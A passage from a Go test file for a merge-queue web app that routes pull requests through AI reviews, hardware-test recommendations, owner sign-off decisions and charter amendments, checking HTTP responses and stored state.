	for _, want := range []string{"#810", "Experimental", "Testing recommended (optional)", "Recommended test:", "Test Recommendation Report", "KV page eviction under backpressure", "Send to Test", `id="send-test-dialog"`} {
		if !strings.Contains(html, want) {
			t.Fatalf("GET /merge-ready missing %q", want)
		}
	}
	if issues, ierr := e.st.CheckStateInvariants(ws.ID); ierr != nil || len(issues) != 0 {
		t.Fatalf("CheckStateInvariants after review+rec: err=%v issues=%+v", ierr, issues)
	}

	// 2. Click "Send to Testing" -> fires decoupled Testing canvas run (kind="testing").
	pcode, loc, _ := c.post("/w/o/r/merge-ready/810/test", url.Values{
		"csrf": {c.csrf()},
		"from": {"/w/o/r/merge-ready"},
	})
	if pcode != http.StatusSeeOther || !strings.Contains(loc, "/w/o/r/workflow-runs/") {
		t.Fatalf("POST /merge-ready/810/test: code=%d loc=%q", pcode, loc)
	}
	waitFor(t, "testing workflow done", func() bool {
		runs, _ := e.st.WorkflowRuns(ws.ID, 10)
		for _, r := range runs {
			if r.Kind == workflow.Testing && r.Item == 810 {
				return r.Status == "done"
			}
		}
		return false
	})

	// 3. Failed test outcome MUST demote #810 OUT of Ready to merge and INTO Changes Requested!
	qs, err := e.st.GetPRQueueState(ws.ID, 810)
	if err != nil {
		t.Fatalf("GetPRQueueState: %v", err)
	}
	if qs.TestOutcome != "failed" || !strings.Contains(qs.TestReport, "KV page eviction under backpressure") {
		t.Fatalf("expected failed test outcome hydrated with {test:recommendation}; outcome=%q report=%q", qs.TestOutcome, qs.TestReport)
	}
	if qs.ReviewedSHA != sha1 || qs.RunID != run1 {
		t.Fatalf("Testing run must NOT alter PR review freshness: reviewedSHA=%q runID=%d", qs.ReviewedSHA, qs.RunID)
	}
	_, readyAfterFail := c.get("/w/o/r/merge-ready?show=ready")
	if strings.Contains(readyAfterFail, "selene: zero-copy kv page reuse") {
		t.Fatalf("PR #810 with FAILED test report MUST NOT remain in Ready to merge!")
	}
	_, changesAfterFail := c.get("/w/o/r/merge-ready?show=changes")
	for _, want := range []string{"selene: zero-copy kv page reuse", "Failed · rework needed", "memory leak reproduced"} {
		if !strings.Contains(changesAfterFail, want) {
			t.Fatalf("show=changes missing %q after failed test", want)
		}
	}

	// 4. Subsequent PASSING test report with Post-Test Risk: Low restores #810 to Ready to merge,
	// renders Pre-Test Risk -> Post-Test Risk, and switches CTA to "Re-run Testing".
	if err := e.st.SetPRQueueTestReport(ws.ID, 810, c810.UUID, sha1, "## Hardware Test Results\n**Verdict:** PASS (12 passed, 0 failed)\n**Post-Test Risk:** Low\n\nZero leaks observed."); err != nil {
		t.Fatal(err)
	}
	_, readyAfterPass := c.get("/w/o/r/merge-ready?show=ready")
	for _, want := range []string{"selene: zero-copy kv page reuse", "Passed", "Pre-Test Risk: Medium", "Post-Test Risk: Low", "Re-run Testing"} {
		if !strings.Contains(readyAfterPass, want) {
			t.Fatalf("show=ready missing %q after passing test", want)
		}
	}

	// 4b. Verify adversarial parser & verdict invariants directly:
	for _, tc := range []struct {
		report, want string
	}{
		{"**Pass/Fail:** PASS", "passed"},
		{"**Result:** 12 passed, 0 failed — no regressions", "passed"},
		{"**Result:** PASS\n**Overall verdict:** FAIL — leak on TP4", "failed"},
		{"## Verdict\nFAIL — kernel crash", "failed"},
		{"**Status:** Inconclusive (missing weights)", ""},
		{"**Verdict:** NOT PASSED", "failed"},
	} {
		if got := store.ParseTestReportOutcome(tc.report); got != tc.want {
			t.Fatalf("ParseTestReportOutcome(%q) = %q, want %q", tc.report, got, tc.want)
		}
	}
	if v, _ := parseReviewVerdict("### Verdict: Not ready to merge — changes requested"); v != "changes_requested" {
		t.Fatalf("parseReviewVerdict negated ready = %q, want changes_requested", v)
	}
	if err := workflow.EventFromForm(workflow.TestRequested, func(string) string { return "" }, nil).Check(workflow.TestRequested); err != nil {
		t.Fatalf("TestRequested EventFromForm.Check failed: %v", err)
	}
	if err := workflow.EventFromForm(workflow.TestRecommended, func(string) string { return "" }, nil).Check(workflow.TestRecommended); err != nil {
		t.Fatalf("TestRecommended EventFromForm.Check failed: %v", err)
	}
	// Verify stale Merge button is refused after a same-commit test failure!
	_ = e.st.SetPRQueueTestReport(ws.ID, 810, c810.UUID, sha1, "**Verdict:** FAIL — broken")
	mcode, mloc, _ := c.post("/w/o/r/merge-ready/810/merge", url.Values{
		"csrf": {c.csrf()}, "sha": {sha1}, "method": {"squash"}, "from": {"/w/o/r/merge-ready"},
	})
	if mcode != http.StatusSeeOther || !strings.Contains(mloc, "error=Cannot+merge") {
		t.Fatalf("stale Merge button must refuse merging PR with failed test: code=%d loc=%q", mcode, mloc)
	}

	// 5. New commit sha2 + re-review atomically clears prior commit's test recommendation & report.
	const sha2 = "2222222222222222222222222222222222222222"
	_ = e.st.SavePull(ws.ID, 810, store.PullInfo{State: "open", Base: "main", HeadRef: "feat", HeadSHA: sha2})
	if err := e.st.UpsertPRQueueReview(ws.ID, 810, store.PRQueueReviewUpdate{
		CaseUUID:      c810.UUID,
		ReviewedSHA:   sha2,
		RunID:         run1 + 100,
		ReviewedAt:    time.Now().UTC(),
		ReviewSummary: "### Recommendation: Ready To Merge\n\nRe-reviewed clean.",
		ReviewReport:  "### Recommendation: Ready To Merge\n\nRe-reviewed clean.",
		Model:         "gemini-4-neon",
	}); err != nil {
		t.Fatal(err)
	}
	qs2, _ := e.st.GetPRQueueState(ws.ID, 810)
	if qs2.TestRecommendation != "" || qs2.TestReport != "" || qs2.TestOutcome != "" {
		t.Fatalf("re-review on sha2 must clear stale sha1 test artifacts; got rec=%q rep=%q out=%q", qs2.TestRecommendation, qs2.TestReport, qs2.TestOutcome)
	}
	if issues, ierr := e.st.CheckStateInvariants(ws.ID); ierr != nil || len(issues) != 0 {
		t.Fatalf("CheckStateInvariants final: err=%v issues=%+v", ierr, issues)
	}
}

func TestCountSectionItemsAndBuildMergeCardFallback(t *testing.T) {
	if got := countSectionItems("None."); got != 0 {
		t.Fatalf("expected 0 for None., got %d", got)
	}
	if got := countSectionItems("No blockers found."); got != 0 {
		t.Fatalf("expected 0 for No blockers found., got %d", got)
	}
	report := `### Recommendation: Ready To Merge

## Merge Risk
**Level:** Low
- Fast-path performance preserved.

## Blockers
None.

## Should Fix
None.

## Subtract / Simplify
1. **Delete dead param:**
   - nested detail line should not double count
2. **Deduplicate helper:** second item
3. **Reuse existing parser:** third item
4. **Trim boilerplate:** fourth item

## Nits
- **Nit 1:** first bullet
- **Nit 2:** second bullet
- **Nit 3:** third bullet
- **Nit 4:** fourth bullet
`
	e := newEnv(t)
	ws := &store.Workspace{ID: 1, Name: "org/repo"}
	card := e.ui.buildMergeCard(ws, store.MergeReadyItem{
		WorkspaceID:   1,
		WorkspaceName: "org/repo",
		Number:        642,
		HeadSHA:       "209de9df",
		ReviewedSHA:   "209de9df",
		MergeRisk:     "medium_high",
		ReviewSummary: "Ready to merge; clean refactor with optional simplifications.",
		ReviewReport:  report,
	}, workflow.ModelRef{}, wsTestInfo{})
	if card.BlockersCount != 0 || card.ShouldFixCount != 0 || card.SimplifyCount != 4 || card.NitsCount != 4 {
		t.Fatalf("unexpected counts: blockers=%d shouldFix=%d simplify=%d nits=%d",
			card.BlockersCount, card.ShouldFixCount, card.SimplifyCount, card.NitsCount)
	}
	if card.MergeRiskLabel != "Low" {
		t.Fatalf("expected post-review Merge Risk 'Low' to override pre-review medium_high, got %q", card.MergeRiskLabel)
	}

	// Verify real blockers also count & set bad tone even without a summary count line.
	crReport := `### Recommendation: Changes Requested

## Blockers
1. **Race condition in cache**
   - sub-bullet detail
2. **OOB stride overflow**

## Should Fix
1. **Add regression test**
`
	cardCR := e.ui.buildMergeCard(ws, store.MergeReadyItem{
		WorkspaceID:   1,
		WorkspaceName: "org/repo",
		Number:        643,
		HeadSHA:       "abcdef12",
		ReviewedSHA:   "abcdef12",
		ReviewSummary: "Changes requested due to two verified bugs.",
		ReviewReport:  crReport,
	}, workflow.ModelRef{}, wsTestInfo{})
	if cardCR.BlockersCount != 2 || cardCR.ShouldFixCount != 1 {
		t.Fatalf("expected blockers=2 shouldFix=1, got blockers=%d shouldFix=%d", cardCR.BlockersCount, cardCR.ShouldFixCount)
	}
	if len(cardCR.Findings) == 0 || cardCR.Findings[0].Label != "Blockers" || cardCR.Findings[0].Count != 2 || cardCR.Findings[0].Tone != "bad" {
		t.Fatalf("expected red Blockers:2 stat, got %+v", cardCR.Findings)
	}
}

// TestMergeReadyFollowUpModelPinning verifies that /merge-ready exposes active frontier reviewer
// models (with live online counts) in both the Frontier Review and Ask Frontier Follow-up modals,
// and that selecting a model pins review_jobs.allowed_models on both PRFollowUp and PRSuperReview
// ExternalReview runs (and appends steering when not already interpolated).
func TestMergeReadyFollowUpModelPinning(t *testing.T) {
	e := newEnv(t)
	gh := &recordingMergeGH{}
	e.ui.gh = gh

	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("o/r", derek, "flare-autobot", "tok-good")
	if err != nil {
		t.Fatal(err)
	}

	// Register two active frontier reviewer tokens: one online gpt-6.2-astra and one online gemini-4-neon.
	tokAstra, _, err := e.st.CreateReviewerAPIToken(derek, "astra-worker", ws.ID, "astra_dev", "gpt-6.2-astra", 30)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := e.st.UpdateReviewerStatus(tokAstra.ID, store.ReviewerStatusUpdate{State: "ready"}); err != nil {
		t.Fatal(err)
	}
	tokNeon, _, err := e.st.CreateReviewerAPIToken(derek, "neon-worker", ws.ID, "neon_dev", "gemini-4-neon", 30)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := e.st.UpdateReviewerStatus(tokNeon.ID, store.ReviewerStatusUpdate{State: "ready"}); err != nil {
		t.Fatal(err)
	}

	raw := func(v any) json.RawMessage { b, _ := json.Marshal(v); return b }
	g := workflow.Graph{
		Defaults: workflow.ModelDefaults{Super: workflow.ModelRef{Model: "gemini-4-neon"}},
		Nodes: []workflow.Node{
			{ID: "ev1", Type: "pr_ready", Name: "PR First Ready"},
			{ID: "mqmain", Type: workflow.MergeQueue, Name: "Merge Queue", Settings: raw(workflow.MergeQueueSettings{
				ReviewReport: "{input.report}", Trial: false,
			})},
			{ID: "sr1", Type: workflow.PRSuperReview, Name: "PR Super Review"},
			{ID: "exsr", Type: workflow.ExternalReview, Name: "Frontier Final Review", Settings: raw(workflow.ExternalReviewSettings{
				AllowedModels: "gemini-4-neon, gpt-6.2-astra",
				Instruction:   "Perform a full frontier review.",
				TimeoutHours:  6,
				LeaseMinutes:  20,
			})},
			{ID: "fu1", Type: workflow.PRFollowUp, Name: "PR Follow-up"},
			{ID: "exfu", Type: workflow.ExternalReview, Name: "Frontier Follow-up", Settings: raw(workflow.ExternalReviewSettings{
				AllowedModels: "gemini-4-neon, gpt-6.2-astra",
				Instruction:   "Answer the maintainer follow-up: {run:question}",
				TimeoutHours:  6,
				LeaseMinutes:  20,
			})},
		},
		Links: []workflow.Link{
			{From: "ev1", Out: "out", To: "mqmain", In: "in"},
			{From: "sr1", Out: "out", To: "exsr", In: "in"},
			{From: "fu1", Out: "out", To: "exfu", In: "in"},
		},
	}
	if _, err := e.st.SaveWorkflow(ws.ID, workflow.PR, 0, string(raw(g)), derek); err != nil {
		t.Fatal(err)
	}
	if err := e.st.SetWorkflowLive(ws.ID, workflow.PR, true, derek); err != nil {
		t.Fatal(err)
	}

	// PR #96: already reviewed by gemini-4-neon (shows Ask Frontier Follow-up).
	seedPRReview(t, e, ws, 96, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "Optimize ring attention", author: "alice", association: "MEMBER",
		headSHA: "sha96", reviewedSHA: "sha96",
		summary:    "### Recommendation: Ready To Merge\n\nClean.",
		risk:       "Low",
		finalModel: "gemini-4-neon",
	})
	// PR #97: reviewed by local DeepSeek (shows Frontier Review).
	seedPRReview(t, e, ws, 97, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "Add FP4 GEMM tile", author: "bob", association: "CONTRIBUTOR",
		headSHA: "sha97", reviewedSHA: "sha97",
		summary:    "### Recommendation: Ready To Merge\n\nClean.",
		risk:       "Medium",
		finalModel: "deepseek-4.1-flash-1017",
	})
	gh.conflicts = []github.OpenPRConflict{
		{Number: 96, Title: "Optimize ring attention", Author: "alice", HeadSHA: "sha96", BaseRef: "main", Mergeable: "MERGEABLE"},
		{Number: 97, Title: "Add FP4 GEMM tile", Author: "bob", HeadSHA: "sha97", BaseRef: "main", Mergeable: "MERGEABLE"},
	}

	c := e.signIn("derek")
	code, body := c.get("/w/o/r/merge-ready")
	if code != http.StatusOK {
		t.Fatalf("GET /merge-ready: %d", code)
	}
	for _, want := range []string{
		`<select name="model">`,
		`Any available frontier reviewer`,
		`gpt-6.2-astra (1 online)`,
		`gemini-4-neon (1 online)`,
	} {
		if !strings.Contains(body, want) {
			t.Fatalf("GET /merge-ready missing %q", want)
		}
	}

	// 1. Follow-up pinned to gpt-6.2-astra opens a review_job restricted to gpt-6.2-astra.
	pcode, loc, _ := c.post("/w/o/r/merge-ready/96/followup", url.Values{
		"csrf":     {c.csrf()},
		"from":     {"/w/o/r/merge-ready"},
		"model":    {"gpt-6.2-astra"},
		"question": {"Check ring wrap-around boundary."},
	})
	if pcode != http.StatusSeeOther || !strings.Contains(loc, "/w/o/r/workflow-runs/") {
		t.Fatalf("POST followup: code=%d loc=%q", pcode, loc)
	}
	var fuJob store.ReviewJob
	waitFor(t, "followup review job opened", func() bool {
		jobs, _ := e.st.ListReviewJobs(ws.ID, "open", 10)
		for _, j := range jobs {
			if j.ItemNumber == 96 {
				fuJob = j
				return true
			}
		}
		return false
	})
	if fuJob.AllowedModels != "gpt-6.2-astra" {
		t.Fatalf("followup job AllowedModels = %q, want %q", fuJob.AllowedModels, "gpt-6.2-astra")
	}
	if !strings.Contains(fuJob.Instruction, "Check ring wrap-around boundary.") {
		t.Fatalf("followup job instruction missing question: %q", fuJob.Instruction)
	}

	// 2. Steered Frontier Review pinned to gpt-6.2-astra opens an ExternalReview job with AllowedModels + steering.
	scode, sloc, _ := c.post("/w/o/r/merge-ready/97/super-review", url.Values{
		"csrf":     {c.csrf()},
		"from":     {"/w/o/r/merge-ready"},
		"model":    {"gpt-6.2-astra"},
		"steering": {"Audit warp divergence on tail K."},
	})
	if scode != http.StatusSeeOther || !strings.Contains(sloc, "/w/o/r/workflow-runs/") {
		t.Fatalf("POST super-review: code=%d loc=%q", scode, sloc)
	}
	var srJob store.ReviewJob
	waitFor(t, "super-review job opened", func() bool {
		jobs, _ := e.st.ListReviewJobs(ws.ID, "open", 10)
		for _, j := range jobs {
			if j.ItemNumber == 97 {
				srJob = j
				return true
			}
		}
		return false
	})
	if srJob.AllowedModels != "gpt-6.2-astra" {
		t.Fatalf("super-review job AllowedModels = %q, want %q", srJob.AllowedModels, "gpt-6.2-astra")
	}
	if !strings.Contains(srJob.Instruction, "## Maintainer Steering\nAudit warp divergence on tail K.") {
		t.Fatalf("super-review job instruction missing Maintainer Steering: %q", srJob.Instruction)
	}
}

// TestMergeReadySearchAndPendingDecisions verifies:
// 1. Cross-tab search (?q=...) finds stale/changes-requested PRs regardless of active tab.
// 2. Pending decisions (?show=decisions) aggregates live workflow approvals, owner sign-off
//    adjudications, and executive-summary optional hardware test recommendations.
// 3. Recording an owner decision updates the Case File, clears Pending Decisions for that SHA,
//    and optionally amends the Workspace Charter under ## Owner Adjudications.
// 4. Declining optional hardware testing clears it from Pending Decisions without failing the PR.
// 5. Frontier review attribution uses (LIL Discord: handle) with no GitHub @mention cross-link.
func TestMergeReadySearchAndPendingDecisions(t *testing.T) {
	e := newEnv(t)
	gh := &recordingMergeGH{}
	e.ui.gh = gh

	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("o/r", derek, "flare-autobot", "tok-good")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := e.st.SaveCharter(ws.ID, 1, "# Project Charter\n\nKeep changes measured.", derek); err != nil {
		t.Fatal(err)
	}

	// Seed PR #829 in Changes Requested + Stale with both owner sign-off needed and test recommendation.
	c829, run829, _ := seedPRReview(t, e, ws, 829, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "feat(export): defer graph executables", author: "jcartu", association: "CONTRIBUTOR",
		headSHA: "166b5b08225c9ceb39354a9938bdb7189130ebc0", reviewedSHA: "971f50ef2487b6db58ef0d61acd7986befc9e6f7",
		summary: "### Recommendation: Changes Requested\n\nMissing maintainer sign-off for reversing #262.",
		risk:    "high", finalModel: "gemini-4-neon",
	})
	if err := e.st.UpsertPRQueueReview(ws.ID, 829, store.PRQueueReviewUpdate{
		CaseUUID:      c829.UUID,
		ReviewedSHA:   "971f50ef2487b6db58ef0d61acd7986befc9e6f7",
		RunID:         run829,
		ReviewedAt:    time.Now().UTC(),
		ReviewSummary: "### Recommendation: Changes Requested\n\nRound 3 at 166b5b0 cleanly resolved every CPU-addressable Round-2 issue across schema.rs, packed_initializers.rs, and capture.py.",
		ReviewReport:  "### Recommendation: Changes Requested\n\nRound 3 at 166b5b0 cleanly resolved every CPU-addressable Round-2 issue across schema.rs, packed_initializers.rs, and capture.py with lots of detail that should NOT be used as the decision prompt.\n\n## Blockers\n1. **Record explicit maintainer sign-off for reversing #262 (3919c1db) and bumping format_version to 3.**\n   - **Fix:** Obtain explicit maintainer sign-off on both the #262 retention reversal and v3 format bump before merge.",
		HasMergeRisk:  true,
		MergeRisk:     "high",
		Model:         "gemini-4-neon",
	}); err != nil {
		t.Fatal(err)
	}
	if b, merr := json.Marshal(cachedOwnerBrief{
		Version:    ownerBriefVersion,
		SHA:        "166b5b08225c9ceb39354a9938bdb7189130ebc0",
		Needed:     true,
		Contention: "Whether to stop compiling CUDA graphs during export (reversing [#262]) and bump the model file format to v3.",
		Essence:    "Today, model export retains compiled graphs from [#262]. This PR removes that retention by default to reduce memory and introduces format v3.",
		Paths: []ownerBriefPath{
			{Label: "Path A — Approve both changes", Pros: []string{"Reduces export memory."}, Cons: []string{"Errors surface later at load time."}},
			{Label: "Path B — Keep current policy", Pros: []string{"Keeps export-time validation."}, Cons: []string{"Keeps higher export memory."}},
		},
	}); merr == nil {
		_ = e.st.SetCaseValue(c829.UUID, "merge_ready:owner_brief", string(b), "owner_brief")
	}
	// Seed PR #37 whose review mentions "Charter" and Python "Exception" in unrelated sections — must NOT show as Owner Sign-Off!
	c37, run37, _ := seedPRReview(t, e, ws, 37, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "Wire situ_moe into Inkling", author: "bob", association: "CONTRIBUTOR",
		headSHA: "37373737", reviewedSHA: "37373737",
		summary: "### Recommendation: Changes Requested\n\nCharter & value fit passed. Fix Python RuntimeException in helper.",
		risk:    "medium", finalModel: "gemini-4-neon",
	})
	_ = e.st.UpsertPRQueueReview(ws.ID, 37, store.PRQueueReviewUpdate{
		CaseUUID: c37.UUID, ReviewedSHA: "37373737", RunID: run37, ReviewedAt: time.Now().UTC(),
		ReviewSummary: "### Recommendation: Changes Requested\n\nCharter fit clean.",
		ReviewReport:  "### Recommendation: Changes Requested\n\n- [PASS] Charter & value fit: aligned.\n\n## Blockers\n1. Avoid broad Exception catch.",
		Model:         "gemini-4-neon",
	})
	if err := e.st.SetPRQueueTestRecommendation(ws.ID, 829, c829.UUID, "166b5b08225c9ceb39354a9938bdb7189130ebc0",
		"**Optional Test Recommendation — PR #829**\n\n**What to cover (risk hypotheses)**\n- Live ignition export to flare run replay.\n\n**Estimated time**\n~45-75 min\n\n**Hardware required**\n- cn7 only (GB10)"); err != nil {
		t.Fatal(err)
	}

	// Seed a pending Human Approval (Bypass Low Value Review) on PR #76.
	_ = e.st.SaveItem(ws.ID, store.Item{
		Number: 76, Kind: "pr", Title: "Add sparse attention helper", State: "open", Author: "alice",
		HeadSHA: "aaaa76", Created: time.Now().UTC(), Updated: time.Now().UTC(),
	}, nil)
	apGraph := `{"nodes":[{"id":"ev1","type":"pr_ready","name":"PR First Ready"},{"id":"ap76","type":"approval","name":"Bypass Low Value Review"}],"links":[{"from":"ev1","out":"out","to":"ap76","in":"in"}]}`
	run76, err := e.st.StartWorkflowRun(store.WorkflowRun{
		WorkspaceID: ws.ID, Kind: workflow.PR, EventNode: "ev1", Item: 76, HeadSHA: "aaaa76", Graph: apGraph,
	}, []string{"ev1", "ap76"}, derek)
	if err != nil {
		t.Fatal(err)
	}
	_ = e.st.SetWorkflowStep(run76, store.WorkflowStep{NodeID: "ev1", Status: "done", Port: "out"})
	_ = e.st.SetWorkflowStep(run76, store.WorkflowStep{NodeID: "ap76", Status: "waiting", StartedAt: time.Now()})
	ap76, err := e.st.OpenApproval(run76, "ap76", "Flagged as overlapping another PR.", "Approve override?", time.Now().Add(2*time.Hour))
	if err != nil {
		t.Fatal(err)
	}

	c := e.signIn("derek")

	// 1. Cross-tab search finds PR #829 even from default show=ready tab.
	code, qBody := c.get("/w/o/r/merge-ready?q=829")
	if code != http.StatusOK || !strings.Contains(qBody, "feat(export): defer graph executables") {
		t.Fatalf("cross-tab search ?q=829 failed: code=%d", code)
	}
	code, qAuthor := c.get("/w/o/r/merge-ready?q=jcartu")
	if code != http.StatusOK || !strings.Contains(qAuthor, "#829") {
		t.Fatalf("cross-tab search ?q=jcartu failed: code=%d", code)
	}

	// 2. Pending decisions tab renders all 3 decision types.
	code, decBody := c.get("/w/o/r/merge-ready?show=decisions")
	if code != http.StatusOK {
		t.Fatalf("GET ?show=decisions: %d", code)
	}
	for _, want := range []string{
		"Pending decisions",
		"Bypass Low Value Review",
		"Add sparse attention helper",
		"Owner Sign-Off",
		"Whether to stop compiling CUDA graphs during export",
		"https://github.com/o/r/issues/262",
		"Edit Workspace Charter",
		"charter-dialog",
		"jcartu",
		"Contributor",
		"Decline / Dismiss",
		"Recommended Hardware Tests",
		"Live ignition export to flare run replay.",
		"~45-75 min",
		"cn7 only (GB10)",
		"Decline Testing",
	} {
		if !strings.Contains(decBody, want) {
			t.Fatalf("?show=decisions missing %q", want)
		}
	}
	if strings.Contains(decBody, "Wire situ_moe into Inkling") {
		t.Fatalf("PR #37 with unrelated Charter + Exception must NOT appear in Pending decisions")
	}
	if strings.Contains(decBody, "Decision needed:</strong> Round 3 at 166b5b0") {
		t.Fatalf("Owner decision excerpt must show the actionable question, not intro boilerplate")
	}

	// 2b. Decision sub-filters (?dtype=testing and ?dtype=owner) isolate only the requested section.
	_, testOnly := c.get("/w/o/r/merge-ready?show=decisions&dtype=testing")
	if !strings.Contains(testOnly, "Recommended Hardware Tests") || strings.Contains(testOnly, "Owner Sign-Off &amp; Scope Adjudications") || strings.Contains(testOnly, "Workflow Approvals &amp; Escalations") {
		t.Fatalf("dtype=testing should render only Recommended Hardware Tests")
	}
	_, ownerOnly := c.get("/w/o/r/merge-ready?show=decisions&dtype=owner")
	if !strings.Contains(ownerOnly, "Owner Sign-Off &amp; Scope Adjudications") || strings.Contains(ownerOnly, "Recommended Hardware Tests") {
		t.Fatalf("dtype=owner should render only Owner Sign-Off & Scope Adjudications")
	}

	// 3. Record owner decision + amend Charter -> saves to Case File + Charter rev 2 + clears Owner Sign-Off.
	pcode, loc, _ := c.post("/w/o/r/merge-ready/829/decision", url.Values{
		"csrf":          {c.csrf()},
		"sha":           {"166b5b08225c9ceb39354a9938bdb7189130ebc0"},
		"from":          {"/w/o/r/merge-ready?show=decisions"},
		"decision":      {"Approved reversing #262 deferred instantiation provided cn7 A/B measurement passes."},
		"amend_charter": {"on"},
	})
	if pcode != http.StatusSeeOther || !strings.Contains(loc, "amended+Charter") {
		t.Fatalf("POST decision: code=%d loc=%q", pcode, loc)
	}
	gotCase, _ := e.st.CaseByNumber(ws.ID, 829)
	if !strings.Contains(gotCase.Contents, "Approved reversing #262 deferred instantiation") {
		t.Fatalf("owner decision missing from case file: %s", gotCase.Contents)
	}
	gotCharter, err := e.st.Charter(ws.ID, 0)
	if err != nil || gotCharter.Rev != 3 || !strings.Contains(gotCharter.Body, "## Owner Adjudications") || !strings.Contains(gotCharter.Body, "PR #829") {
		t.Fatalf("expected Charter rev 3 with Owner Adjudications, got rev=%d err=%v body=%q", gotCharter.Rev, err, gotCharter.Body)
	}

	// 4. Decline optional hardware testing -> clears #829 from Recommended Hardware Tests without failing PR.
	dcode, dloc, _ := c.post("/w/o/r/merge-ready/829/test-decline", url.Values{
		"csrf": {c.csrf()},
		"sha":  {"166b5b08225c9ceb39354a9938bdb7189130ebc0"},
		"from": {"/w/o/r/merge-ready?show=decisions"},
	})
	if dcode != http.StatusSeeOther || !strings.Contains(dloc, "Declined+hardware+testing") {
		t.Fatalf("POST test-decline: code=%d loc=%q", dcode, dloc)
	}
	qs829, _ := e.st.GetPRQueueState(ws.ID, 829)
	if qs829.TestOutcome != "declined" {
		t.Fatalf("expected TestOutcome=declined, got %q", qs829.TestOutcome)
	}

	// 5. Approve workflow approval #76 from Pending Decisions with note -> resolves approval & appends to case + charter.
	acode, aloc, _ := c.post(fmt.Sprintf("/w/o/r/workflow-runs/%d/approvals/%d", run76, ap76.ID), url.Values{
		"csrf":          {c.csrf()},
		"answer":        {"approved"},
		"note":          {"Keep PR #76 open; covers distinct sparse layout."},
		"record_case":   {"on"},
		"amend_charter": {"on"},
		"from":          {"/w/o/r/merge-ready?show=decisions"},
	})
	if acode != http.StatusSeeOther || !strings.Contains(aloc, "show=decisions") {
		t.Fatalf("POST approval from decisions: code=%d loc=%q", acode, aloc)
	}
	gotCharter3, _ := e.st.Charter(ws.ID, 0)
	if gotCharter3.Rev != 4 || !strings.Contains(gotCharter3.Body, "Keep PR #76 open") {
		t.Fatalf("expected Charter rev 4 with approval rationale, got rev=%d body=%q", gotCharter3.Rev, gotCharter3.Body)
	}

	// Pending decisions tab should now be empty!
	_, decAfter := c.get("/w/o/r/merge-ready?show=decisions")
	if !strings.Contains(decAfter, "All clear") {
		t.Fatalf("expected Pending decisions tab to be empty after resolving all 3 items")
	}

	// 6. Verify Frontier Review GitHub attribution never emits an @mention that cross-links unrelated GitHub accounts.
	tokRev, _, err := e.st.CreateReviewerAPIToken(derek, "drock-neon", ws.ID, "D-Rock", "gemini-4-neon", 30)
	if err != nil {
		t.Fatal(err)
	}
	extGraph := `{"nodes":[{"id":"ex1","type":"external_review","name":"Frontier Final Review"},{"id":"p1","type":"post","name":"Post Review"}],"links":[{"from":"ex1","out":"completed","to":"p1","in":"in"}]}`
	extRunID, _ := e.st.StartWorkflowRun(store.WorkflowRun{WorkspaceID: ws.ID, Kind: workflow.PR, EventNode: "ev", Item: 829, Graph: extGraph}, []string{"ex1", "p1"}, derek)
	_ = e.st.SetWorkflowStep(extRunID, store.WorkflowStep{NodeID: "ex1", Status: "done", Port: "completed"})
	job, _ := e.st.OpenReviewJob(store.ReviewJob{WorkspaceID: ws.ID, RunID: extRunID, NodeID: "ex1", ItemKind: "pr", ItemNumber: 829, Title: "T", Instruction: "I", ExpiresAt: time.Now().Add(time.Hour)})
	claimed, _ := e.st.ClaimReviewJob(ws.ID, job.ID, tokRev, 20)
	_, _ = e.st.SubmitReviewJob(job.ID, claimed.ClaimID, tokRev, "LGTM", "Report", "gemini-4-neon")
	extRun, _ := e.st.WorkflowRun(extRunID)
	var g workflow.Graph
	_ = json.Unmarshal([]byte(extGraph), &g)
	vals := map[string]string{}
	e.ui.fillReviewCreditTag(&runState{ws: ws, g: g, run: extRun}, workflow.Node{ID: "p1", Type: workflow.Post}, "Review\n\n{run:review_credit}", vals)
	if strings.Contains(vals["run:review_credit"], "@D-Rock") || !strings.Contains(vals["run:review_credit"], "(LIL Discord: D-Rock)") {
		t.Fatalf("unexpected review_credit attribution: %q", vals["run:review_credit"])
	}
}

func TestOwnerDecisionExecutiveBriefAndNuanceChips(t *testing.T) {
	// 1. Unit test extractDecisionRefLinks: skip bare filenames (broken 404 links & dupes),
	// keep repo-root files (AGENTS.md), and deduplicate by short label.
	refs := extractDecisionRefLinks(
		"Reverses #262 (helios/src/core/schema.rs:183, schema.rs:183, AGENTS.md:205-208, ignition/preparation/runtime_core.py:282-291, runtime_core.py:282-291).",
		"o/r", "166b5b0", 829,
	)
	var labels []string
	schemaCount := 0
	for _, rf := range refs {
		labels = append(labels, rf.Label)
		if rf.Label == "schema.rs:183" {
			schemaCount++
			if !strings.Contains(rf.URL, "/blob/166b5b0/helios/src/core/schema.rs#L183") {
				t.Fatalf("schema.rs chip URL wrong: %q", rf.URL)
			}
		}
	}
	if schemaCount != 1 {
		t.Fatalf("expected exactly 1 schema.rs:183 chip, got %d (labels=%v)", schemaCount, labels)
	}
	joined := strings.Join(labels, ",")
	for _, want := range []string{"#262", "schema.rs:183", "AGENTS.md:205-208", "runtime_core.py:282-291"} {
		if !strings.Contains(joined, want) {
			t.Fatalf("missing expected nuance chip %q in %v", want, labels)
		}
	}

	// 2. Unit test linkifyBriefIssueRefs.
	linked := linkifyBriefIssueRefs("Added in [#262] and extended by #430 (already linked [#10](https://github.com/o/r/issues/10), self #829).", "o/r", 829)
	if !strings.Contains(linked, "[#262](https://github.com/o/r/issues/262)") || !strings.Contains(linked, "[#430](https://github.com/o/r/issues/430)") {
		t.Fatalf("linkifyBriefIssueRefs missed refs: %q", linked)
	}
	if strings.Contains(linked, "issues/829") || strings.Contains(linked, "issues/10](https://github.com/o/r/issues/10)") {
